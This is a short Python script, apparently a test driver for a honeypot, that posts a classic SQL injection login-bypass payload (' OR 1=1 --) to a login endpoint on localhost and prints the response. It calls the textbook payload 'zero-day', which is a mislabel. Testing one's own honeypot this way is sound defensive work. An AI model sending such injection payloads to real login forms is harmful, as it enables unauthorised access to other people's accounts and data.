import requests

def trigger_attack():
    url = "http://localhost:5000/login"
    
    # Payload with SQL injection
    payload = {
        "username": "' OR 1=1 --",
        "password": "password123"
    }
    
    print(f"[ATTACK SIM] Sending zero-day payload to {url}...")
    
    try:
        response = requests.post(url, json=payload)
        print(f"[ATTACK SIM] HTTP Status Code: {response.status_code}")
        print(f"[ATTACK SIM] Response Text: {response.text}")
    except requests.exceptions.ConnectionError:
        print("[ERROR] Could not connect to the honeypot. Is honeypot.py running?")

if __name__ == '__main__':
    trigger_attack()
